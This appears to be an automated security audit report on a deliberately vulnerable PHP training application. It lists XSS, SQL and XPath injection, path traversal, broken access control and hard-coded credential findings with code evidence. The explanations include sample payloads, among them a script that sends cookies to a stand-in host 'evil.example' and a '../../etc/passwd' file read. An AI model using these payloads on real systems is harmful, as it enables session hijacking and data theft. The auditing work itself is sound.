
## challenges/single/AccessControlMatrix/index.php



### MEDIUM Reflected Cross-Site Scripting
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
            $string = "<h4>User $_POST[user] [".
                $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: The `user` and `resource` POST parameters are concatenated directly into HTML without encoding. An attacker can submit a request such as `user=<script>alert(1)</script>` or `resource=<script>alert(1)</script>`; when the lesson page is rendered, the script executes in the victim's browser, allowing session theft, CSRF, or defacement.

### HIGH Broken Access Control via Excessive Privilege Assignment
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-285
- **Evidence**:
```
            \jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: `$roleId2` is the `user` role and `$permId5` is the `account_manager` permission (defined on line 123). This grants a low-privileged user role access to the sensitive `account_manager` resource. An authenticated user in the `user` role can request that resource and be authorized, violating least privilege and allowing unauthorized access to account management functionality.

## challenges/single/BusinessLayerAccessControl/index.php



### CRITICAL Broken access control: unauthorized arbitrary user deletion
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```
              } elseif ($_POST['action'] == "Delete") {
                  $loggedUser = $this->getSessionData(self::SESSION_NAME);

                  if ($_POST['user'] == $loggedUser) {
                      //User trying to delete himself. Error!!
                      $this->addErrorMessage("Cannot delete itself");
                  } else {

                      $loggedInUserRole = $this->getRole($loggedUser);
                      if ($loggedInUserRole == "employee") {
                          $this->setCompleted(true);
                      }

                      $this->deleteUser($_POST['user']);
                  }
```
- **Explanation**: The Delete handler does not require an authenticated session or an admin role before calling `deleteUser()`. An attacker can send `POST action=Delete&user=<id>` without logging in, or while authenticated as a low-privileged employee, to delete arbitrary user records, including admin accounts. This allows data destruction, denial of service, and removal of privileged accounts.

### HIGH Missing authentication for sensitive user data disclosure
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87`
- **CWE**: CWE-306
- **Evidence**:
```
              } elseif ($_POST['action'] == "View") {
                  $this->showScreen3();
                  return true;
```
- **Explanation**: The View handler calls `showScreen3()` without checking whether the requester is authenticated or authorized. `showScreen3()` uses `$_POST['user']` to fetch and render any user's record, including salary, credit card number, and card limit. An attacker can enumerate user IDs and read sensitive PII/financial data by sending `POST action=View&user=<id>`.

### HIGH Insecure password storage
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```
          $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored in the database in plaintext and compared directly to the submitted password. If the database, backup, or log is compromised, all user credentials are exposed and can be reused elsewhere. The application should store salted password hashes and verify them using a memory-hard hashing function.

### MEDIUM Hard-coded credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:305`
- **CWE**: CWE-798
- **Evidence**:
```
          \jf::SQL(
              "INSERT INTO ".self::TABLE_NAME.
              "(role, first_name, last_name, password, street, city, phone, salary, cc_no, cc_limit) values
              ('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
              'New York, NY', '443-689-0192', '55000', '2578546969853547', '5000'),
              ('employee', 'Curly', 'Stooge', 'curly', '1112 Crusoe Lane',
              'New York, NY', '410-667-6654', '50000', 'NA', '0'),
              ('employee', 'Eric', 'Walker', 'eric', '1160 Prescott Rd',
              'New York, NY', '410-667-6654', '13000', 'NA', '0'),
              ('employee', 'Tom', 'Cat', 'tom', '2211 HyperThread Rd',
              'New York, NY', '443-599-0762', '80000', '5481360857968521', '30000'),
              ('manager', 'Moe', 'Stooge', 'moe', '3013 AMD Ave',
              'New York, NY', '443-938-5301', '140000', 'NA', '0'),
              ('manager', 'David', 'Giambi', 'david', '5132 DIMM Avenue',
              'New York, NY', '610-521-8413', '100000', '6981754825018101', '10000'),
              ('admin', 'John', 'Wayne', 'john', '129 Third St',
              'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
          );
```
- **Explanation**: The reset method seeds the application with known plaintext credentials, including an administrator account. Anyone with access to the source code, repository, or seed data can authenticate as these users, including admin, leading to account takeover and privilege escalation.

## challenges/single/FailOpenAuthentication/index.php



### CRITICAL Fail-open authentication on exception
- **File**: `challenges/single/FailOpenAuthentication/index.php:76`
- **CWE**: CWE-755
- **Evidence**:
```
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session is created before credential validation. If any exception occurs while evaluating the credentials, the catch block does not delete the session and marks the lesson completed, so the pre-created session is treated as authenticated. An attacker can force exceptional conditions by manipulating authentication parameters (e.g., missing or malformed `password`), bypassing authentication and obtaining an authenticated session.

### HIGH Stored cross-site scripting via unescaped username
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
<form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
```
- **Explanation**: `$username` is derived from `$_POST['username']` and stored in the session without validation or output encoding. When the session is rendered, an attacker-controlled value such as `<script>` is inserted directly into HTML, allowing script execution in the context of the application for that session.

### LOW Hardcoded authentication credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: The application's authentication credentials are hardcoded in source code. Anyone with access to the source, repository, or deployed artifact can extract them and authenticate, enabling unauthorized access.

## challenges/single/ForcedBrowsing/index.php



### [MEDIUM] Broken access control via guessable configuration endpoint
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-285
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: Access to the configuration page is controlled only by a user-supplied request value (`__r`) ending in `/conf`, with no authentication or authorization check. An attacker can trigger the configuration page by requesting a URL such as `/?__r=/conf` or by supplying a matching cookie/POST value, resulting in forced browsing of a sensitive configuration page and lesson state change. In a production deployment this could expose configuration details or enable privileged actions such as admin password reset.

## challenges/single/ForgotPassword/index.php



### [HIGH] Hard-coded credentials
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The admin username, password-recovery secret, and password are embedded directly in source code. Anyone with access to the repository, backup, or deployed source can obtain the admin credentials and the secret needed to trigger password disclosure, enabling account takeover.

### [HIGH] Insecure password recovery mechanism
- **File**: `challenges/single/ForgotPassword/index.php:73`
- **CWE**: CWE-640
- **Evidence**:
```
              if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
                  // If the submission is correct
                  $this->setCompleted(true);
  
                  //Remove the form
                  $this->htmlContent = substr($this->htmlContent, 0, strpos($this->htmlContent, "<!--BeginForm-->"));
  
                  //Show the password
                  $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                  $this->htmlContent .= $message;
              } else {
                  //Invalid combination
                  $this->addErrorMessage("Invalid Request.");
              }
```
- **Explanation**: The application discloses the account password after a guessable username/favorite-color check, without authentication, rate limiting, or a one-time reset token. An attacker can brute-force or enumerate the small color space and obtain the password, leading to account takeover.

## challenges/single/HTTPOnly/index.php



### [MEDIUM] Sensitive cookie lacks HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` is set with a session-like value but with the `HttpOnly` flag explicitly disabled. If the application is vulnerable to XSS or any other client-side script injection, an attacker can read this cookie via `document.cookie` and exfiltrate it, potentially enabling session hijacking or account takeover if the cookie is used for session identification. The cookie should be set with `httponly=true` (and `secure=true` if served over HTTPS).

## challenges/single/HiddenFields/index.php



### [HIGH] Hidden Field Parameter Tampering
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602
- **Evidence**:
```
        if (isset($_POST['submit'])) {

            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
        }
```
- **Explanation**: The server trusts client-supplied hidden form fields `quantity` and `price` to calculate a charge and decide lesson completion. An attacker can intercept the POST request and modify these fields (e.g., set `price` to a low, zero, or negative value) without any server-side price lookup, authorization check, or validation. This allows manipulation of the reported amount charged and trivial completion of the lesson by sending `price < 3000`.

## challenges/single/LogSpoofing/index.php



### HIGH Reflected Cross-Site Scripting via unencoded username output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is reflected into the HTML response without output encoding. An attacker can submit a payload such as `<script>alert(document.cookie)</script>` as the username, causing it to be rendered and executed in the victim's browser. This can lead to session hijacking, credential theft, or malicious actions performed under the victim's identity.

## challenges/single/NumericSQLInjection/index.php



### [CRITICAL] SQL Injection via unvalidated `station` parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `$id` value is derived directly from `$_POST['station']` on line 106 and concatenated into a SQL query without sanitization or parameterization. An attacker can supply malicious input such as `101 OR 1=1` to bypass the intended filter, or use `UNION SELECT` to extract data from other tables. Depending on the database driver configuration, stacked queries may also be possible, allowing data modification or deletion.

### [MEDIUM] Reflected Cross-Site Scripting via unescaped `station` parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:88`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The `station` POST parameter is inserted directly into HTML output without encoding. An attacker can submit a payload such as `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>` in the `station` field, which will be reflected in the response and executed in the victim’s browser. This can lead to session hijacking, credential theft, or forced malicious actions.

## challenges/single/PathBasedAccessControl/index.php



### HIGH Path Traversal / Arbitrary File Read
- **File**: `challenges/single/PathBasedAccessControl/index.php:87`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
    $this->htmlContent .= "</pre>";
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory and used in `file_exists()` and `file_get_contents()` without any validation, normalization, or allowlist check. An attacker can submit values such as `../../etc/passwd` or `../../config.php` to read files outside the intended directory, potentially exposing source code, configuration files, credentials, or other sensitive local files.

## challenges/single/SessionFixation/index.php



## challenges/single/WeakAuthenticationCookie/index.php



### [HIGH] Weak Authentication Cookie
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91`
- **CWE**: CWE-330
- **Evidence**:
```
            if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME1);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME2);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
                // If the cookie is correctly guessed
                $this->showWelcomeMessage(self::USERNAME3);
                $this->setCompleted(true);
            }
```
- **Explanation**: The `AuthCookie` value is derived from a known username and the hard-coded salt `12345` using a trivial, reversible transformation (`encode()` increments each character by one and reverses the string). An attacker can compute the expected cookie value for `alice` (or any known user) and set `AuthCookie` to that value, bypassing login and impersonating the user. This allows unauthenticated access to authenticated functionality and completion of the challenge.

## challenges/single/XPATHInjection/index.php



### HIGH XPath Injection
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-94
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `username` and `pass` values are concatenated directly into an XPath expression without sanitization or validation. An attacker can inject XPath syntax to alter the predicate, for example by breaking out of the quoted string and forcing the expression to evaluate as true. This allows authentication bypass and unauthorized retrieval of employee data such as `loginID`, `accountno`, and `salary`.

## challenges/single/XSS1/index.php



### HIGH Reflected Cross-Site Scripting via pin parameter
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```
$message = "Sorry, the pin '$pin' is Invalid";
$this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The `pin` value from `$_POST['pin']` is inserted into the HTML response without output encoding when it is not numeric or not exactly three characters long. An attacker can submit a crafted value such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` or an event-handler payload, causing arbitrary JavaScript to execute in the victim's browser. This can allow session cookie theft, form-field exfiltration, or other client-side attacks.

## challenges/single/XSS2/index.php



### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: The `message` value is taken from `$_POST['message']`, stored in the database without sanitization, and later rendered directly into HTML without output encoding. An attacker can submit a message containing a script or event handler, such as `<script>document.location='https://evil.example/?c='+document.cookie</script>`, which will execute in the browsers of users who view the stored message. This can lead to session hijacking, credential theft, defacement, or other client-side attacks.

## challenges/single/XSS3/index.php



### MEDIUM Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
            $this->addMessage($_POST['message']);
```
- **Explanation**: The user-supplied `message` POST parameter is passed directly to `addMessage()` without output encoding or validation. If the lesson framework renders these messages in the HTML response, an attacker can submit a payload such as `<img src=x onerror=...>` and have arbitrary JavaScript execute in the victim's browser, enabling session hijacking, defacement, or further client-side attacks.
